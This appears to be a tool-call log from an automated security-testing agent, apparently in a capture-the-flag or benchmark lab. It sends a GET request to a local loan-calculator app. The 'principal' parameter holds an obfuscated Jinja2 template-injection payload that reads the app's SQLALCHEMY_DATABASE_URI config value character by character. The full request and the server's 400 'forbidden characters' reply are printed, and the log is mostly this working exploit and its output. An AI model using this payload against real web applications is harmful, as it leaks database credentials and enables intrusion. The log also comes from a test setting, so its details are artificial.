# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-19
- **Identifier**: uri_value_char_set_probe
- **Call ID**: 3JDYZ71IJb3e8bsa46PmqC8RWrZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%if 'a' in (val ~ '')%}{%print(1)%}{%endif%}{%if 'e' in (val ~ '')%}{%print(2)%}{%endif%}{%if 'i' in (val ~ '')%}{%print(3)%}{%endif%}{%if 'o' in (val ~ '')%}{%print(4)%}{%endif%}{%if 'u' in (val ~ '')%}{%print(5)%}{%endif%}{%if '0' in (val ~ '')%}{%print(6)%}{%endif%}{%if '1' in (val ~ '')%}{%print(7)%}{%endif%}{%if '.' in (val ~ '')%}{%print(8)%}{%endif%}{%if '-' in (val ~ '')%}{%print(9)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1227 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25if+%27a%27+in+%28val+~+%27%27%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27e%27+in+%28val+~+%27%27%29%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27i%27+in+%28val+~+%27%27%29%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%27o%27+in+%28val+~+%27%27%29%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27u%27+in+%28val+~+%27%27%29%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%270%27+in+%28val+~+%27%27%29%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%271%27+in+%28val+~+%27%27%29%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%27.%27+in+%28val+~+%27%27%29%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+%27-%27+in+%28val+~+%27%27%29%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 295ns, connect: 448.521µs, server: 2.926213ms, total: 3.87092ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-2003805774.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 07:12:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
[info] searching keyword pattern: loan_principal
``````````

## STDERR

(empty)
